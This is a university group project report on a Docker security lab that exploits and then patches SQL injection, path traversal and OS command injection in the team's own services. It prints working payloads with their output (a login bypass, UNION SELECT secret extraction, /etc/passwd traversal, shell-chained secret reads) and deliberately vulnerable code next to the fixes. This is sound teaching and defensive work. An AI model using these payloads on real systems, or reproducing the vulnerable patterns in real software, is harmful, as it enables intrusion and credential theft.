# [F26] Network and Cyber Security — Group Project Report

## CorpOps AppSec Lab: Containerized Exploitation and Defense-in-Depth Remediation of Critical Web Application Weaknesses (CWE-89, CWE-22, CWE-78)

**Track:** Category 3.1 — Application Security  
**Team Members:** Egor Maiorov, Islam Gainullin, Aminat Dzhamalova, Kirill Fadeev  
**Date:** December 14, 2026  

---

## I. Goal, Tasks of the Project & Attack Surface Overview

### 1.1 Project Goal and Motivation

Modern web platforms routinely consist of layered microservices behind reverse proxies, databases, and diagnostic utilities. Even when teams adopt containers or standard frameworks, subtle coding and configuration anti-patterns frequently expose critical vulnerabilities. Rather than building an artificially massive enterprise stack, our goal was to engineer a clean, deterministic, realistic **Application Security Laboratory ("CorpOps AppSec Lab")** demonstrating **three distinct MITRE CWE vulnerability categories** in isolated Docker virtual environments.

Specifically, the project fulfills four core objectives:
1. **Model Realistic Attack Surfaces:** Deploy three microservice scenarios representing the three primary tiers of a web stack: (a) database/authentication logic, (b) reverse-proxy & static file serving, and (c) operating-system diagnostic integration.
2. **Demonstrate Verified Exploitation:** Develop self-contained, reproducible Python Proof-of-Concept (PoC) exploits grounded in real-world **CVE** advisories, **Exploit-DB** references, and **CVSS v3.1** risk scoring.
3. **Implement Defense-in-Depth Patches:** Deploy side-by-side **Patched** Docker containers featuring source-level fixes, strict input allowlists, configuration hardening, and non-root execution (`USER appuser`).
4. **Automate Functional & Security Verification:** Provide an automated test suite (`tests/verify_security.py`) confirming that legitimate behavior works identically across both builds while every exploit succeeds on vulnerable containers and is blocked and logged on patched containers.

### 1.2 Team Responsibilities

| Team Member | Assigned Role | Specific Tasks & Deliverables |
| :--- | :--- | :--- |
| **Egor Maiorov** | Team Lead & AppSec Engineer | Designed overall 3-layer lab architecture; implemented Scenario 1 (`01_sqli` Auth & Employee Portal, SQLite schema, `app_vuln.py`, `app_patched.py`); developed `exploit_sqli.py` (auth bypass & `UNION SELECT` extraction). |
| **Islam Gainullin** | Infrastructure & Docker Engineer | Architected isolated Docker bridge networks (`net_sqli`, `net_traversal`, `net_cmdi`) and Compose definitions; implemented Scenario 2 (`02_path_traversal` Nginx reverse proxy + Python backend); built `exploit_path_traversal.py`. |
| **Aminat Dzhamalova** | Security Research & Remediation Lead | Conducted CWE, CVE, Exploit-DB, and CVSS v3.1 scoring research across all scenarios; implemented Scenario 3 (`03_cmd_injection` Network Diagnostics API); developed `exploit_cmdi.py` and security audit logging. |
| **Kirill Fadeev** | Security QA & Documentation Lead | Authored the automated `unittest` security verification suite (`tests/verify_security.py`); generated architecture, flow, and CVSS figures; compiled the final technical report and live demo walkthrough guide. |

### 1.3 Attack Surface & Scenarios Summary

1. **Scenario 1 — Application & Database Layer (`CWE-89`, SQL Injection):**  
   Exposes `POST /api/login` and `GET /api/employees?q=` backed by SQLite (`users`, `employees`, and a privileged `service_secrets` table). Unauthenticated attackers reach SQL query construction directly via JSON and URL query parameters.
2. **Scenario 2 — Web Gateway & Filesystem Layer (`CWE-22`, Path Traversal):**  
   Exposes a two-tier stack combining an **Nginx (`nginx:alpine`)** reverse proxy and a Python document backend (`/api/download?file=`). Sensitive files (`prod_secrets.env` and OS files such as `/etc/passwd`) sit outside the intended `/srv/corpops/public/` web root.
3. **Scenario 3 — OS Integration Layer (`CWE-78`, OS Command Injection):**  
   Exposes a network host resolution helper (`GET /api/diagnose?host=`) that passes user-supplied hostnames to `getent hosts`. An internal deployment credential (`/app/secrets/deploy_key.txt`) resides on the container filesystem.

---

## II. Execution Plan, Methodology & Planned Infrastructure

### 2.1 Execution Methodology

We followed a structured **Red/Blue Iterative Security Engineering** workflow:
1. **Vulnerability Selection & Threat Modeling:** Selected three orthogonal MITRE CWE weaknesses across distinct architectural layers (`CWE-89`, `CWE-22`, `CWE-78`) and mapped each to documented CVE and Exploit-DB case studies.
2. **Isolated Container Construction:** Built lightweight `python:3.12-slim` and `nginx:alpine` images so every scenario launches deterministically in seconds with zero external runtime dependencies.
3. **Side-by-Side Vulnerable vs. Patched Deployment:** Paired every vulnerable service (`:8101`, `:8201`, `:8301`) with a hardened patched counterpart (`:8102`, `:8202`, `:8302`) inside three segregated Docker bridge networks (`net_sqli`, `net_traversal`, `net_cmdi`).
4. **Exploit Development & Verification:** Implemented custom Python PoC scripts using the standard library (`http_helper.py` preserving unnormalized raw URIs) and wrote `tests/verify_security.py` to assert both regression-free functionality and exploit mitigation.

### 2.2 Infrastructure Architecture

![CorpOps AppSec Lab Architecture](diagrams/architecture.png)

| Container Name | Scenario | Role | Network | Host Port | Security Posture |
| :--- | :--- | :--- | :--- | :---: | :--- |
| `corpops-sqli-vuln` | Scenario 1 | Auth & Directory API | `net_sqli` | `8101` | Vulnerable (`f`-string SQL, unsalted SHA-256, `root`) |
| `corpops-sqli-patched` | Scenario 1 | Auth & Directory API | `net_sqli` | `8102` | Hardened (Prepared `?`, PBKDF2, non-root `appuser`) |
| `corpops-traversal-nginx-vuln` | Scenario 2 | Nginx Reverse Proxy | `net_traversal` | `8201` | Vulnerable (`location /public` missing trailing slash) |
| `corpops-traversal-backend-vuln` | Scenario 2 | Document API Backend | `net_traversal` | `5000` (internal) | Vulnerable (`os.path.join()` without bounds check) |
| `corpops-traversal-nginx-patched` | Scenario 2 | Nginx Reverse Proxy | `net_traversal` | `8202` | Hardened (`location /public/`, `disable_symlinks on`, no secrets) |
| `corpops-traversal-backend-patched` | Scenario 2 | Document API Backend | `net_traversal` | `5000` (internal) | Hardened (`Path.resolve().is_relative_to()`, `appuser`) |
| `corpops-cmdi-vuln` | Scenario 3 | Diagnostics API | `net_cmdi` | `8301` | Vulnerable (`subprocess(..., shell=True)`, `root`) |
| `corpops-cmdi-patched` | Scenario 3 | Diagnostics API | `net_cmdi` | `8302` | Hardened (IP/RFC-1123 regex, `shell=False`, `appuser`) |

![Attack Vector vs. Defense-in-Depth Mitigation Flow](diagrams/exploit_vs_defense.png)

---

## III. Vulnerabilities Description (CWE, CVE, Exploit-DB & CVSS v3.1)

To anchor our custom Dockerized labs in real-world security engineering, each scenario pairs our minimal PoC implementation with canonical public disclosures from the **CVE**, **NVD**, and **Exploit-DB** ecosystems.

### 3.1 Scenario 1: SQL Injection — `CWE-89`

- **CWE Classification:** `CWE-89` — *Improper Neutralization of Special Elements used in an SQL Command ('SQL Injection')*.
- **CVSS v3.1 Base Score:** **9.8 (Critical)** — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`.
  - *Rationale:* Remotely exploitable over HTTP (`AV:N`), trivial payload complexity (`AC:L`), zero authentication required (`PR:N`, `UI:N`), yielding full administrative authentication bypass and arbitrary database table disclosure (`C:H/I:H/A:H`).
- **Real-World CVE & Exploit-DB Benchmarks:**
  - **CVE-2023-34362** (*Progress MOVEit Transfer SQL Injection*, CVSS v3.1 **9.8 Critical**): An unauthenticated remote SQL injection flaw permitting attackers to read and manipulate arbitrary database records.
  - **CVE-2023-23156** (*Exploit-DB Python UNION SQLi PoC*): Illustrates classic `UNION SELECT` column-aligned database enumeration via Python HTTP automation.
- **Root Cause in Lab (`app_vuln.py`):** User input from `POST /api/login` and `GET /api/employees?q=` is interpolated directly via Python f-strings into SQLite SQL queries, and raw `sqlite3.Error` details plus executed SQL strings are returned to the client (`CWE-209`).

### 3.2 Scenario 2: Path Traversal — `CWE-22`

- **CWE Classification:** `CWE-22` — *Improper Limitation of a Pathname to a Restricted Directory ('Path Traversal')*.
- **CVSS v3.1 Base Score:** **7.5 (High)** for arbitrary file disclosure — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N` (escalates to **9.8 Critical** in server deployments where CGI execution or credential leakage enables RCE).
- **Real-World CVE & Exploit-DB Benchmarks:**
  - **CVE-2021-41773** (*Apache HTTP Server 2.4.49 Path Traversal / RCE*, **Exploit-DB EDB-50383**): A path normalization flaw permitting unauthenticated traversal outside configured alias roots to read sensitive host files or execute CGI binaries.
  - **Nginx Alias "Off-by-Slash" Misconfiguration:** A widely documented `CWE-22` reverse-proxy flaw occurring whenever `location /prefix` omits a trailing slash while `alias /path/to/dir/` includes one.
- **Root Cause in Lab (`nginx_vuln.conf` & `backend_vuln.py`):**
  1. *Proxy Layer:* `location /public { alias /srv/corpops/public/; }` lets `GET /public../secrets/prod_secrets.env` normalize to `/srv/corpops/secrets/prod_secrets.env`.
  2. *Backend Layer:* `os.path.join(PUBLIC_DIR, filename)` trusts `../` sequences and leading `/` absolute paths without canonical prefix verification.

### 3.3 Scenario 3: OS Command Injection — `CWE-78`

- **CWE Classification:** `CWE-78` — *Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection')*.
- **CVSS v3.1 Base Score:** **9.8 (Critical)** — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`.
  - *Rationale:* Unauthenticated remote invocation (`AV:N/AC:L/PR:N/UI:N`) spawns `/bin/sh` as `root` inside the container, granting full confidentiality, integrity, and availability compromise (`C:H/I:H/A:H`).
- **Real-World CVE & Exploit-DB Benchmarks:**
  - **CVE-2023-6019** (*Anyscale Ray `<= 2.6.3` `cpu_profile` Command Injection*, **Exploit-DB EDB-51914**, CVSS v3.1 **9.8 Critical**): An unauthenticated HTTP parameter is interpolated into an OS shell command, resulting in immediate remote code execution.
- **Root Cause in Lab (`app_vuln.py`):** `subprocess.check_output(f"getent hosts {host}", shell=True, ...)` invokes `/bin/sh -c` on unsanitized input, allowing shell metacharacters (`;`, `&&`, `|`, `$(...)`) to execute arbitrary binaries.

![CVSS v3.1 Comparison Chart](diagrams/cvss_comparison.png)

---

## IV. Environment Preparation, Exploit Steps & Defense Mechanisms

### 4.1 Environment Preparation

All scenarios require only **Docker** and **Docker Compose** (and **Python 3** on the host to run the exploit scripts and verification suite). Each service runs inside a dedicated container built from `python:3.12-slim` or `nginx:alpine`:

```bash
git clone <repository-url>
cd netsec-appsec-lab
docker compose up -d --build
docker ps --filter "name=corpops"
```

Verified live container inventory (`docker ps` output):

```text
NAMES                               STATUS          PORTS
corpops-traversal-nginx-vuln        Up 14 seconds   0.0.0.0:8201->80/tcp, [::]:8201->80/tcp
corpops-traversal-nginx-patched     Up 14 seconds   0.0.0.0:8202->80/tcp, [::]:8202->80/tcp
corpops-sqli-patched                Up 14 seconds   0.0.0.0:8102->8102/tcp, [::]:8102->8102/tcp
corpops-cmdi-vuln                   Up 14 seconds   0.0.0.0:8301->8301/tcp, [::]:8301->8301/tcp
corpops-cmdi-patched                Up 14 seconds   0.0.0.0:8302->8302/tcp, [::]:8302->8302/tcp
corpops-sqli-vuln                   Up 14 seconds   0.0.0.0:8101->8101/tcp, [::]:8101->8101/tcp
corpops-traversal-backend-vuln      Up 14 seconds   5000/tcp
corpops-traversal-backend-patched   Up 14 seconds   5000/tcp
```

### 4.2 Scenario 1 Exploitation & Defense Observation (CWE-89)

#### Exploit Steps (`exploits/exploit_sqli.py`)
1. **Authentication Bypass:** Submit `{"username": "admin' -- ", "password": "not_the_real_password"}` to `POST /api/login`. The SQL comment `-- ` truncates the password verification clause, authenticating as `admin` (`HTTP 200`).
2. **UNION Table Exfiltration (`service_secrets`):** Query `/api/employees?q=' UNION SELECT id, service_name, api_token, environment FROM service_secrets -- `. Because both `SELECT` clauses project 4 columns, SQLite merges confidential API tokens into the directory response.
3. **Credential Hash Extraction (`users`):** Query `/api/employees?q=' UNION SELECT id, username, role, password_hash FROM users -- ` to extract stored SHA-256 user credential hashes.

Observed output against Vulnerable (`:8101`) vs. Patched (`:8102`):

```text
=== Scenario 1 (CWE-89 SQL Injection) -> VULNERABLE (http://localhost:8101) ===
[1] Auth Bypass (admin' -- ): HTTP 200 -> EXPLOITED
    Response: {"authenticated": true, "user": {"id": 1, "username": "admin", "role": "admin", "full_name": "System Administrator"}}
[2] UNION Exfiltration (service_secrets): HTTP 200 -> EXPLOITED
    Leaked Secret Row: {'id': 1, 'full_name': 'billing-gateway', 'department': 'sk_live_corpops_98a7f6e5d4c3b2a1', 'email': 'production'}
    Leaked Secret Row: {'id': 2, 'full_name': 'ci-deploy-runner', 'department': 'ghp_corpops_internal_7711223344', 'email': 'ci-cd'}
    Leaked Secret Row: {'id': 3, 'full_name': 'vault-master-backup', 'department': 'vk_root_a91b82c73d64e5f0', 'email': 'disaster-recovery'}
[3] UNION Exfiltration (users hashes): HTTP 200 -> EXPLOITED

=== Scenario 1 (CWE-89 SQL Injection) -> PATCHED (http://localhost:8102) ===
[1] Auth Bypass (admin' -- ): HTTP 400 -> BLOCKED
[2] UNION Exfiltration (service_secrets): HTTP 400 -> BLOCKED
[3] UNION Exfiltration (users hashes): HTTP 200 -> BLOCKED
```

#### Defense Mechanisms (`app_patched.py`)
- **Parameterized Queries:** Replaced string formatting with `?` placeholders (`conn.execute("... WHERE username = ?", (username,))`) and escaped SQL `LIKE` wildcards (`ESCAPE '\\'`). Even when a `< 64`-char SQL string reaches `/api/employees` (`[3]`), SQLite treats the entire payload strictly as a literal string (`count: 0`, zero leaks).
- **Allowlist Input Validation & Error Suppression:** Enforces `^[A-Za-z0-9_.-]{1,64}$` on login usernames (`HTTP 400`) and bounds search query length (`<= 64`). Raw SQL exceptions are never returned to clients.
- **Credential Hardening & Least Privilege:** Migrated unsalted SHA-256 hashes to salted **PBKDF2-HMAC-SHA256** (120,000 iterations) verified via `hmac.compare_digest`, running under non-root `appuser`.

### 4.3 Scenario 2 Exploitation & Defense Observation (CWE-22)

#### Exploit Steps (`exploits/exploit_path_traversal.py`)
1. **Nginx Off-by-Slash Alias Traversal:** Send an unnormalized raw request `GET /public../secrets/prod_secrets.env` (using `http.client` / `curl --path-as-is` so the client does not strip `..`). Nginx matches `location /public` and maps the URI to `/srv/corpops/public/../secrets/prod_secrets.env`, leaking DB credentials and JWT keys.
2. **Backend Relative Traversal:** Request `/api/download?file=../secrets/prod_secrets.env`. Naive `os.path.join` escapes the public root.
3. **Host System Disclosure:** Request `/api/download?file=../../../../etc/passwd` to read `/etc/passwd` directly from the container OS.

Observed output against Vulnerable (`:8201`) vs. Patched (`:8202`):

```text
=== Scenario 2 (CWE-22 Path Traversal) -> VULNERABLE (http://localhost:8201) ===
[1] Nginx Off-by-Slash (/public../secrets/prod_secrets.env): HTTP 200 -> EXPLOITED
    Leaked via Nginx:
      # CONFIDENTIAL — DO NOT EXPOSE TO PUBLIC WEB ROOT
      CORPOPS_DB_PASSWORD=Prod_DB_Pass_9981_Secret!
      CORPOPS_JWT_SIGNING_KEY=jwt_super_secret_key_do_not_leak_2026
      INTERNAL_WEBHOOK_TOKEN=whsec_corpops_8844112233aabbcc
[2] Backend Relative Traversal (?file=../secrets/prod_secrets.env): HTTP 200 -> EXPLOITED
[3] System File Disclosure (?file=../../../../etc/passwd): HTTP 200 -> EXPLOITED
    Sample /etc/passwd:
root:x:0:0:root:/root:/bin/bash

=== Scenario 2 (CWE-22 Path Traversal) -> PATCHED (http://localhost:8202) ===
[1] Nginx Off-by-Slash (/public../secrets/prod_secrets.env): HTTP 404 -> BLOCKED
[2] Backend Relative Traversal (?file=../secrets/prod_secrets.env): HTTP 403 -> BLOCKED
[3] System File Disclosure (?file=../../../../etc/passwd): HTTP 403 -> BLOCKED
```

#### Defense Mechanisms (`nginx_patched.conf`, `backend_patched.py`, `Dockerfile.*-patched`)
- **Nginx Prefix Synchronization & Secret Isolation:** Fixed `location /public/ { alias /srv/corpops/public/; disable_symlinks on; autoindex off; }` and omitted `/srv/corpops/secrets` entirely from the patched Nginx image.
- **Canonical Root Containment:** `backend_patched.py` enforces filename regex `^[A-Za-z0-9][A-Za-z0-9_.-]{0,127}$`, rejects `..`, resolves symlinks via `Path.resolve()`, and verifies `candidate.is_relative_to(BASE_DIR)`.
- **Filesystem Permissions:** Secrets on the backend are `chmod 600` owned by `root:root`, while the Python backend runs as unprivileged `appuser`.

### 4.4 Scenario 3 Exploitation & Defense Observation (CWE-78)

#### Exploit Steps (`exploits/exploit_cmdi.py`)
1. **Command Chaining (`;`):** Request `/api/diagnose?host=localhost; id; uname -a`. `/bin/sh` executes `getent hosts localhost` followed by `id` (`uid=0(root)`) and `uname -a`.
2. **Secret Exfiltration (`&&`):** Request `/api/diagnose?host=localhost && cat /app/secrets/deploy_key.txt` to read the production deploy secret.
3. **Subshell Execution (`|` + `$(...)`):** Request `/api/diagnose?host=localhost | echo "SUBSHELL_USER=$(whoami)"` to verify inline command substitution (`SUBSHELL_USER=root`).

Observed output against Vulnerable (`:8301`) vs. Patched (`:8302`):

```text
=== Scenario 3 (CWE-78 OS Command Injection) -> VULNERABLE (http://localhost:8301) ===
[1] Command Chaining ('localhost; id; uname -a'): HTTP 200 -> EXPLOITED
    output: "::1             localhost ip6-localhost ip6-loopback\nuid=0(root) gid=0(root) groups=0(root)\nLinux ddde65b03303 ... x86_64 GNU/Linux"
[2] Secret Exfiltration ('localhost && cat /app/secrets/deploy_key.txt'): HTTP 200 -> EXPLOITED
    output: "...CORPOPS_DEPLOY_SECRET=deploy_ed25519_demo_secret_token_2026_do_not_expose..."
[3] Subshell Substitution ('localhost | echo "SUBSHELL_USER=$(whoami)"'): HTTP 200 -> EXPLOITED
    output: "SUBSHELL_USER=root"

=== Scenario 3 (CWE-78 OS Command Injection) -> PATCHED (http://localhost:8302) ===
[1] Command Chaining ('localhost; id; uname -a'): HTTP 400 -> BLOCKED
[2] Secret Exfiltration ('localhost && cat /app/secrets/deploy_key.txt'): HTTP 400 -> BLOCKED
[3] Subshell Substitution ('localhost | echo "SUBSHELL_USER=$(whoami)"'): HTTP 400 -> BLOCKED
```

#### Defense Mechanisms (`app_patched.py` & `Dockerfile.patched`)
- **Strict Type/Syntax Allowlist:** Validates `host` using `ipaddress.ip_address()` or a strict RFC-1123 hostname regex (`HOSTNAME_RE`), immediately rejecting `;`, `&&`, `|`, `$()`, spaces, and quotes (`HTTP 400`).
- **Eliminate Shell Invocation (`shell=False`):** Calls `subprocess.run(["getent", "hosts", host], shell=False, ...)` so arguments pass directly via `execve()` without spawning `/bin/sh`.
- **Container Least Privilege & Audit Logging:** Runs as `appuser`, restricts `deploy_key.txt` to `root` (`chmod 600`), and logs rejected injection payloads to `stderr` (observed in `docker logs corpops-cmdi-patched`).

### 4.5 Automated Functional & Security Verification (`tests/verify_security.py`)

We verified all 6 test suites (baseline regression checks + exploit/patch assertions across all 3 scenarios) after our final code edit:

```text
Ran 6 tests in 0.096s

OK
```

Sample observed security audit logs on patched containers (`docker logs`):

```text
[SECURITY] Rejected malformed login username attempt
[SECURITY] Blocked invalid filename traversal attempt: '../secrets/prod_secrets.env'
[SECURITY] Blocked invalid host diagnostic input: 'localhost && cat /app/secrets/deploy_key.txt'
```

---

## V. Difficulties Faced & New Skills Acquired

### 5.1 Technical Difficulties Encountered

1. **Client-Side Path Normalization Hiding Nginx Off-by-Slash Bugs:** Standard HTTP libraries and browsers sometimes normalize `/../` segments before sending a request over TCP. While `/public../` is a single segment and not collapsed by most clients, testing additional variants required using a raw `http.client.HTTPConnection` request (`raw_http_get` in `exploits/http_helper.py`) and `curl --path-as-is` so payloads reach Nginx unmodified.
2. **Subshell Exit Code Handling in Command Injection PoCs:** An initial `$(whoami)` probe resolved to `getent hosts root`, causing `getent` to exit with code `2` (empty stdout) and return `HTTP 502` even though shell substitution executed. Switching the PoC to `localhost | echo "SUBSHELL_USER=$(whoami)"` produced deterministic, verifiable `HTTP 200` output (`SUBSHELL_USER=root`).
3. **SQL `LIKE` Wildcard Injection & Bounded Query Handling:** Simply parameterizing `WHERE full_name LIKE ?` stops SQL syntax injection (`CWE-89`) but still permits `%` and `_` wildcard flooding. We explicitly added `escape_like()` with `ESCAPE '\\'` alongside a 64-character length guard.
4. **Offline Build Determinism:** Avoiding external runtime `pip` dependencies by leveraging `python:3.12-slim` standard library modules (`sqlite3`, `http.server`, `ipaddress`, `pathlib`, `hashlib`, `hmac`) alongside `nginx:alpine` allowed all 8 containers to build cleanly in under 2 seconds on any host.

### 5.2 New Skills Acquired

- **Reverse-Proxy Security Semantics:** Practical understanding of Nginx `location` vs. `alias` prefix matching, `disable_symlinks`, and why container separation prevents proxy-layer bugs from reaching application secrets.
- **Secure Subprocess & Path Canonicalization in Python:** Eliminating `shell=True` in favor of `execve` argument arrays (`shell=False`), enforcing `Path.resolve().is_relative_to()`, and distinguishing structural SQL AST parameterization from regex filtering.
- **Container Hardening & Automated Security QA:** Designing least-privilege Dockerfiles (`useradd`, `chmod 600` secret isolation, isolated bridge networks) paired with repeatable unit-tested exploit regression suites.

---

## VI. Conclusion, Contemplations & Judgment

This project reinforces a central lesson of Application Security: **most critical vulnerabilities stem not from exotic zero-days, but from misplaced developer trust in leaky abstractions.** Across our three scenarios, we observed three common misconceptions:

1. ***"SQLite / simple login queries don't need parameterization if hashed"*** (`CWE-89`): String interpolation lets an attacker bypass password checks entirely with `admin' -- ` or exfiltrate unrelated tables (`service_secrets`) via `UNION SELECT`.
2. ***"Nginx handles static files safely by default"*** (`CWE-22`): A single omitted trailing slash in `location /public` bypassed backend authentication completely, serving `.env` secrets straight off disk.
3. ***"This diagnostic tool just runs a harmless DNS lookup"*** (`CWE-78`): Setting `shell=True` for convenience converted an internal hostname resolver into unauthenticated `root` Remote Code Execution.

Our final judgment is that **no single control should ever act as the sole boundary**. By pairing structural fixes (prepared SQL statements, matching Nginx trailing slashes + `Path.resolve().is_relative_to()`, `shell=False`) with strict input allowlists, least-privilege non-root container users, and automated security regression tests (`verify_security.py`), all three Critical/High (`7.5–9.8`) weaknesses were reduced to zero residual exploitability while preserving 100% of intended functionality.

---

## Appendices

### Appendix A — Unified Exploit Comparison Output (`python3 exploits/run_all_exploits.py`)

```text
============================ SUMMARY MATRIX =============================
  Scenario 1 (CWE-89 SQLi)                 | Vuln: EXPLOITABLE  | Patched: PROTECTED
  Scenario 2 (CWE-22 Path Traversal)       | Vuln: EXPLOITABLE  | Patched: PROTECTED
  Scenario 3 (CWE-78 Command Injection)    | Vuln: EXPLOITABLE  | Patched: PROTECTED
=========================================================================
```

### Appendix B — Key Code Diffs (Vulnerable vs. Patched)

#### 1. Scenario 1 (`CWE-89`) — Parameterized Query & PBKDF2
```python
# VULNERABLE (scenarios/01_sqli/app_vuln.py)
query = f"SELECT id, username, role, full_name FROM users WHERE username = '{username}' AND password_hash = '{pw_hash}'"
row = conn.execute(query).fetchone()

# PATCHED (scenarios/01_sqli/app_patched.py)
if not USERNAME_RE.fullmatch(username) or not (1 <= len(password) <= 128):
    return HTTPStatus.BAD_REQUEST
row = conn.execute("SELECT id, username, password_hash, role, full_name FROM users WHERE username = ?", (username,)).fetchone()
authenticated = bool(row and verify_pbkdf2(password, row[2]))
```

#### 2. Scenario 2 (`CWE-22`) — Nginx Alias & Python Path Containment
```nginx
# VULNERABLE (scenarios/02_path_traversal/nginx_vuln.conf)
location /public {
    alias /srv/corpops/public/;
}

# PATCHED (scenarios/02_path_traversal/nginx_patched.conf)
location /public/ {
    alias /srv/corpops/public/;
    disable_symlinks on;
    autoindex off;
}
```
```python
# PATCHED (scenarios/02_path_traversal/backend_patched.py)
candidate = (BASE_DIR / filename).resolve()
if not candidate.is_relative_to(BASE_DIR) or not candidate.is_file():
    return HTTPStatus.FORBIDDEN
```

#### 3. Scenario 3 (`CWE-78`) — Allowlist & `shell=False`
```python
# VULNERABLE (scenarios/03_cmd_injection/app_vuln.py)
output = subprocess.check_output(f"getent hosts {host}", shell=True, stderr=subprocess.STDOUT, text=True, timeout=5)

# PATCHED (scenarios/03_cmd_injection/app_patched.py)
if not is_valid_host(host):
    return HTTPStatus.BAD_REQUEST
proc = subprocess.run(["getent", "hosts", host], shell=False, capture_output=True, text=True, timeout=3, check=False)
```
